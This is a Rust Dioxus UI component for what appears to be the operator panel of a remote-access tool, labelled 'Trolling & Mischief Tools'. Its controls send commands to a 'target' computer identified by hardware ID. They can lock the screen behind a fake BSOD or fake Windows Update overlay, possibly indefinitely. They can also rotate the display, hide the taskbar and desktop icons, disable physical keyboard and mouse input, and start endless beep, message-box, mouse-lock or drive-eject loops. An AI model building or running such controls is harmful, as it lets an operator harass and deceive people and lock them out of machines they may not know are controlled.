use dioxus::prelude::*;
use lucide_dioxus::{Monitor, Play, Info};
use shared::models::trolling::*;
use crate::auth_state::AuthState;

#[component]
pub fn TrollingTab(
    hwid: String,
    overlay_active: Signal<bool>,
    overlay_type: Signal<String>,
    overlay_duration: Signal<i32>,
    overlay_time_left: Signal<i32>,
    screen_rotation: Signal<i32>,
    selected_loop: Signal<String>,
    loop_active: Signal<bool>,
    taskbar_hidden: Signal<bool>,
    desktop_hidden: Signal<bool>,
    input_locked: Signal<bool>,
    on_toggle_overlay: EventHandler<()>,
) -> Element {
    let auth = use_context::<AuthState>();
    let left = overlay_time_left();
    let min = left / 60;
    let sec = left % 60;
    let time_string = format!("Active ({:02}:{:02}) 🔴", min, sec);

    let dispatch_trolling = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move |endpoint: &'static str, payload: serde_json::Value| {
            let hwid = hwid.clone();
            let auth = auth.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let _ = c.post(format!("{}/api/clients/{}/trolling/{}", api_url, hwid, endpoint))
                        .json(&payload)
                        .send()
                        .await;
                }
            });
        }
    };

    let fade_style = r#"
        @keyframes premium-fade {
            0%, 100% { opacity: 0.4; }
            50% { opacity: 0.95; }
        }
    "#;

    rsx! {
        style { "{fade_style}" }
        h3 { style: "margin: 0 0 1rem 0; font-size: 1.1rem; font-weight: 600; color: #f8fafc; border-bottom: 1px solid rgba(255, 255, 255, 0.05); padding-bottom: 0.4rem;",
            "Trolling & Mischief Tools"
        }
        
        div { style: "display: flex; flex-direction: column; gap: 0.75rem;",
            
            // Row 1: System Overlay Manager
            div { style: "display: flex; flex-direction: column; gap: 0.75rem; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; justify-content: space-between;",
                    div { style: "display: flex; align-items: center; gap: 10px;",
                        span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                        span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "System Overlay Lock" }
                        span { 
                            style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                            title: "Lock target monitors with a selected overlay type for a predefined duration.",
                            Info { size: 14 }
                        }
                    }
                    if overlay_active() {
                        span { 
                            style: "font-size: 0.72rem; padding: 2px 8px; border-radius: 9999px; font-weight: 600; background: rgba(220, 38, 38, 0.15); color: #ef4444; display: inline-flex; align-items: center; gap: 4px;",
                            if overlay_duration() == 0 {
                                "Active (Indefinite) 🔴"
                            } else {
                                "{time_string}"
                            }
                        }
                    }
                }
                div { style: "display: flex; align-items: center; justify-content: flex-end; gap: 8px; width: 100%;",
                    select {
                        class: "premium-select",
                        style: "width: 140px;",
                        value: "{overlay_type}",
                        disabled: overlay_active(),
                        onchange: move |e| overlay_type.set(e.value()),
                        option { value: "black", "Black Screen" }
                        option { value: "updates", "Fake Win Updates" }
                        option { value: "bsod", "Fake BSOD" }
                    }
                    select {
                        class: "premium-select",
                        style: "width: 110px;",
                        value: "{overlay_duration}",
                        disabled: overlay_active(),
                        onchange: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                overlay_duration.set(val);
                            }
                        },
                        option { value: "0", "Indefinite" }
                        option { value: "10", "10 seconds" }
                        option { value: "30", "30 seconds" }
                        option { value: "60", "1 minute" }
                        option { value: "300", "5 minutes" }
                        option { value: "600", "10 minutes" }
                        option { value: "1800", "30 minutes" }
                    }
                    button {
                        style: format!("padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; {}",
                            if overlay_active() { "background: #dc2626; color: white;" } else { "background: #10b981; color: white;" }
                        ),
                        onclick: move |_| {
                            on_toggle_overlay.call(());
                        },
                        if overlay_active() { "Stop Overlay" } else { "Start Overlay" }
                    }
                }
            }
            
            // Row 2: Screen Orientation
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Screen Orientation" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Rotate the target monitors display angle remotely.",
                        Info { size: 14 }
                    }
                }
                div { style: "display: flex; gap: 4px; background: rgba(0, 0, 0, 0.2); padding: 2px; border-radius: 6px;",
                    for rot in [0, 90, 180, 270] {
                        button {
                            style: format!("padding: 0.25rem 0.6rem; border-radius: 4px; font-size: 0.72rem; font-weight: 600; border: none; cursor: pointer; transition: all 0.15s; {}", if screen_rotation() == rot { "background: #d97706; color: white;" } else { "background: transparent; color: #94a3b8; hover:color: white;" }),
                            onclick: {
                                let dt = dispatch_trolling.clone();
                                move |_| {
                                    screen_rotation.set(rot);
                                    let req = RotationRequest { rotation: rot };
                                    dt("rotation", serde_json::to_value(req).unwrap());
                                }
                            },
                            "{rot}°"
                        }
                    }
                }
            }
            
            // Row 3: Taskbar Toggle
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Hide System Taskbar" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely hide or show the target operating system taskbar instantly.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: taskbar_hidden(),
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |_| {
                                let next_val = !taskbar_hidden();
                                taskbar_hidden.set(next_val);
                                let req = TaskbarRequest { hidden: next_val };
                                dt("taskbar", serde_json::to_value(req).unwrap());
                            }
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }

            // Row 4: Desktop Toggle
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Hide Desktop Icons" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely hide or restore all shortcut icons on the target desktop.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: desktop_hidden(),
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |_| {
                                let next_val = !desktop_hidden();
                                desktop_hidden.set(next_val);
                                let req = DesktopRequest { hidden: next_val };
                                dt("desktop", serde_json::to_value(req).unwrap());
                            }
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }

            // Row 5: Input Lock
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Physical Input Lock" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Disable or enable physical keyboard and mouse input events on the target client computer.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: input_locked(),
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |_| {
                                let next_val = !input_locked();
                                input_locked.set(next_val);
                                let req = InputLockRequest { locked: next_val };
                                dt("input", serde_json::to_value(req).unwrap());
                            }
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }
            
            // Row 6: Infinite Loops
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    if loop_active() {
                        span {
                            class: "w-1.5 h-1.5 rounded-full bg-[#d97706] self-center mx-1.5",
                            style: "box-shadow: 0 0 8px #d97706; animation: premium-fade 1.2s infinite ease-in-out;"
                        }
                    } else {
                        span { style: "color: #d97706; display: flex;", Play { size: 16 } }
                    }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Infinite Loops Preset" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Trigger continuous client tasks like alert spammers or mouse locks natively.",
                        Info { size: 14 }
                    }
                    select {
                        class: "premium-select",
                        style: "width: 140px; margin-left: 8px;",
                        value: "{selected_loop}",
                        onchange: move |e| selected_loop.set(e.value()),
                        option { value: "beep", "Infinite Beeps" }
                        option { value: "msgbox", "MessageBox Spam" }
                        option { value: "mouselock", "Mouse Lock Loop" }
                        option { value: "cdopen", "Optical Drive Spam" }
                    }
                }
                button {
                    style: format!("padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; {}",
                        if loop_active() { "background: #ea580c; color: white;" } else { "background: #d97706; color: white;" }
                    ),
                    onclick: {
                        let dt = dispatch_trolling.clone();
                        move |_| {
                            let next_val = !loop_active();
                            loop_active.set(next_val);
                            let req = LoopRequest { active: next_val, loop_type: selected_loop() };
                            dt("loop", serde_json::to_value(req).unwrap());
                        }
                    },
                    if loop_active() { "Terminate" } else { "Trigger Loop" }
                }
            }
        }
    }
}
